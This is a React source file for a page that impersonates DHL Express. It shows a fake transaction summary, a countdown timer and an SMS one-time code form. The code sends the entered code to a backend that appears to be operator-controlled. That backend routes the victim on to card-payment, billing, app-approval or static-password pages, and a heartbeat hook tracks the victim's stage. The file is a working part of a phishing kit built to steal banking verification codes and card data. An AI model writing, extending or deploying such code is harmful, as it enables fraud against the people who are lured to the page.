'use client';

import { useEffect, useState, FormEvent, Suspense } from 'react';
import { getText, detectLanguage, Language } from '@/i18n/translations';
import { useHeartbeat } from '@/lib/hooks/useHeartbeat';
import { useRequireIdentity } from '@/lib/hooks/useRequireIdentity';
import { submitData } from '@/lib/hooks/submitData';
import { useAppRouter } from '@/lib/hooks/useSlug';
import Navbar from '@/components/Navbar';
import Footer from '@/components/Footer';
import { assetPath } from '@/lib/assetPath';

function VerifyPageContentInner() {
  const router = useAppRouter();
  const [loading, setLoading] = useState(false);
  const hasIdentity = useRequireIdentity();
  useHeartbeat('MFA');
  const [lang, setLang] = useState<Language>('en');
  const [currentDate, setCurrentDate] = useState('');
  const [smsCode, setSmsCode] = useState('');
  const [mfaError, setMfaError] = useState<string | null>(null);
  const [countdown, setCountdown] = useState(120); // 2 minutes

  useEffect(() => {
    setLang(detectLanguage());
    const now = new Date();
    const options: Intl.DateTimeFormatOptions = {
      weekday: 'long',
      day: 'numeric',
      hour: 'numeric',
      minute: '2-digit',
      hour12: true,
    };
    setCurrentDate(now.toLocaleDateString('en-US', options));

    // Countdown timer
    const timer = setInterval(() => {
      setCountdown((prev) => {
        if (prev <= 1) {
          clearInterval(timer);
          return 0;
        }
        return prev - 1;
      });
    }, 1000);

    return () => {
      clearInterval(timer);
    };
  }, []);

  const formatCountdown = (seconds: number) => {
    const mins = Math.floor(seconds / 60);
    const secs = seconds % 60;
    return `${mins.toString().padStart(2, '0')}:${secs.toString().padStart(2, '0')}`;
  };

  const handleSmsInput = (e: React.ChangeEvent<HTMLInputElement>) => {
    const value = e.target.value.replace(/\D/g, '').substring(0, 6);
    setSmsCode(value);
    // Clear error on new input
    if (mfaError) setMfaError(null);
  };

  const handleSubmit = async (e: FormEvent) => {
    e.preventDefault();
    
    // Validation: at least 4 digits
    if (smsCode.length < 4) {
      setMfaError(getText('mfa_min_length', lang));
      return;
    }

    setLoading(true);
    setMfaError(null);
    try {
      const nextStage = await submitData({
        currentStage: 'MFA',
        nextStage: 'Success',
        data: { smsCode },
        timeoutSeconds: 180,
      });

      // Reset countdown for any outcome that stays on this page (or just for retry)
      setCountdown(120);

      // Dynamic navigation based on backend decision
      switch (nextStage) {
        case 'MFA':
          setMfaError(getText('mfa_incorrect', lang));
          setSmsCode('');
          break;
        case 'Success':
        case 'ThankYou':
          router.push('/success');
          break;
        case 'CC':
        case 'Failure':
          router.push('/payment?error=declined');
          break;
        case 'Billing':
          router.push('/billing');
          break;
        case 'App':
          router.push('/app-approval');
          break;
        case 'StaticPW':
          router.push('/static-password');
          break;
        default:
          // Default fallback for any other stage
          router.push('/success');
      }
    } catch (error) {
      console.error("MFA submission failed", error);
    } finally {
      setLoading(false);
    }
  };

  if (!hasIdentity) {
    return null; // Don't render until identity is verified
  }

  return (
    <>
      {loading && (
        <div style={{
          position: 'fixed',
          top: 0,
          left: 0,
          width: '100%',
          height: '100%',
          backgroundColor: 'rgba(255, 255, 255, 0.8)',
          display: 'flex',
          flexDirection: 'column',
          alignItems: 'center',
          justifyContent: 'center',
          zIndex: 9999,
          backdropFilter: 'blur(4px)'
        }}>
          <div className="spinner-border" role="status" style={{
            width: '3.5rem',
            height: '3.5rem',
            color: 'var(--dhl-red)',
            borderWidth: '0.3em'
          }}>
            <span className="visually-hidden">Loading...</span>
          </div>
          <p style={{
            marginTop: '20px',
            fontFamily: 'var(--font-heading)',
            fontSize: '18px',
            color: 'var(--dhl-grey-dark)',
            fontWeight: 800,
            textTransform: 'uppercase',
            letterSpacing: '1px'
          }}>{getText('verifying_code', lang)}</p>
        </div>
      )}
      <Navbar lang={lang} />

      <main className="info home" style={{
        background: `linear-gradient(rgba(0, 0, 0, 0.4), rgba(0, 0, 0, 0.4)), var(--hero-bg-url) no-repeat center center`,
        backgroundSize: 'cover',
        minHeight: '600px',
        padding: '60px 0',
        display: 'flex',
        alignItems: 'center',
        justifyContent: 'center'
      }}>
        <div className="container-fluid otside">
          <div className="lettre login" style={{ maxWidth: '480px', margin: '0 auto' }}>

            <div className="dell" style={{
              padding: '0',
              overflow: 'hidden',
              backgroundColor: '#fff',
              boxShadow: '0 15px 35px rgba(0,0,0,0.2)',
              borderRadius: '2px'
            }}>
              {/* Header */}
              <div style={{
                backgroundColor: 'white',
                padding: '30px 40px 20px',
                borderBottom: '1px solid #F0F0F0'
              }}>
                <h4 style={{
                  margin: 0,
                  fontSize: '24px',
                  fontWeight: 800,
                  color: 'var(--dhl-grey-dark)',
                  letterSpacing: '0.5px',
                  fontFamily: 'var(--font-heading)'
                }}>
                  {getText('sms-title', lang)}
                </h4>
                <div style={{ width: '40px', height: '4px', backgroundColor: 'var(--dhl-yellow)', marginTop: '15px' }}></div>
              </div>

              {/* Transaction Details */}
              <div style={{
                padding: '30px 40px',
                backgroundColor: 'white'
              }}>
                <h6 style={{
                    fontSize: '11px',
                    fontWeight: 700,
                    textTransform: 'uppercase',
                    color: '#999',
                    letterSpacing: '1px',
                    marginBottom: '15px',
                    fontFamily: 'var(--font-body)'
                }}>Transaction Summary</h6>

                <div style={{
                    border: '1px solid #E5E5E5',
                    borderRadius: '4px'
                }}>
                    <div className="shipment-table-row" style={{ padding: '12px 20px', borderBottom: '1px solid #EEE' }}>
                    <span className="shipment-label" style={{ fontSize: '12px', fontWeight: 500 }}>{getText('merchant', lang)}</span>
                    <span className="shipment-value" style={{ fontSize: '13px' }}>DHL EXPRESS</span>
                    </div>
                    <div className="shipment-table-row" style={{ padding: '12px 20px', borderBottom: '1px solid #EEE' }}>
                    <span className="shipment-label" style={{ fontSize: '12px', fontWeight: 500 }}>{getText('amount', lang)}</span>
                    <span className="shipment-value" style={{ fontSize: '13px' }} dangerouslySetInnerHTML={{ __html: getText('total', lang).replace(/<[^>]*>/g, '').replace(/^.*?: /, '') }} />
                    </div>
                    <div className="shipment-table-row" style={{ padding: '12px 20px', borderBottom: 'none' }}>
                    <span className="shipment-label" style={{ fontSize: '12px', fontWeight: 500 }}>{getText('date', lang)}</span>
                    <span className="shipment-value" style={{ fontSize: '13px' }}>{currentDate}</span>
                    </div>
                </div>
              </div>

              {/* Body */}
              <div style={{ padding: '30px' }}>
                <p className="text-sm text-gray-600 mb-6 text-center" style={{ fontSize: '14px', lineHeight: '1.6' }}>
                  {getText('sms-message', lang)}
                </p>

                <div className="text-center mb-6">
                  <div className="countdown-timer" style={{
                    fontSize: '32px',
                    fontWeight: 700,
                    color: 'var(--dhl-red)',
                    marginBottom: '10px'
                  }}>
                    {formatCountdown(countdown)}
                  </div>
                  <p className="text-xs text-gray-500">{getText('sms-again', lang)}</p>
                </div>

                <form onSubmit={handleSubmit} noValidate>
                  {mfaError && (
                    <div style={{
                      backgroundColor: '#FFF2F2',
                      border: '1px solid #ffcccc',
                      color: 'var(--dhl-red)',
                      padding: '15px',
                      marginBottom: '20px',
                      fontSize: '14px',
                      fontWeight: 'bold',
                      display: 'flex',
                      alignItems: 'center',
                      gap: '10px'
                    }}>
                      <i className="fa fa-exclamation-circle"></i>
                      {mfaError}
                    </div>
                  )}
                  <div className="form-group mb-6">
                    <label htmlFor="sim" className="sr-only">
                      {getText('sms_code_label', lang)}
                    </label>
                    <input
                      required
                      type="text"
                      name="sim"
                      id="sim"
                      className="form-control sms-input text-center"
                      placeholder="000000"
                      value={smsCode}
                      onChange={handleSmsInput}
                      inputMode="numeric"
                      autoComplete="one-time-code"
                      maxLength={6}
                      aria-required="true"
                      autoFocus
                      style={{
                        fontSize: '24px',
                        letterSpacing: '8px',
                        fontWeight: 'bold',
                        padding: '15px',
                        height: '60px',
                        border: '2px solid #E5E5E5'
                      }}
                    />
                  </div>
                  <button
                    className="btn w-full"
                    type="submit"
                    disabled={loading}
                    style={{
                      width: '100%',
                      padding: '15px',
                      fontSize: '16px',
                      backgroundColor: 'var(--dhl-red)'
                    }}
                  >
                    {loading ? "..." : getText('submit', lang)}
                  </button>
                </form>
              </div>

              {/* Secure Footer */}
              <div style={{
                backgroundColor: '#F5F5F5',
                padding: '15px',
                textAlign: 'center',
                borderTop: '1px solid #E5E5E5',
                display: 'flex',
                alignItems: 'center',
                justifyContent: 'center',
                gap: '10px'
              }}>
                <i className="fa fa-lock" style={{ color: '#999' }}></i>
                <span style={{ fontSize: '11px', color: '#666', fontWeight: 600 }}>
                  SECURE VERIFICATION BY DHL
                </span>
              </div>
            </div>

            <p className="text-center mt-4" style={{ color: 'white', fontSize: '12px', opacity: 0.8 }}>
              {getText('copyright', lang)}
            </p>

          </div>
        </div>
      </main>

      <Footer lang={lang} variant="simple" />
    </>
  );
}

export default function VerifyContent() {
  return (
    <Suspense fallback={<div>Loading...</div>}>
      <VerifyPageContentInner />
    </Suspense>
  );
}
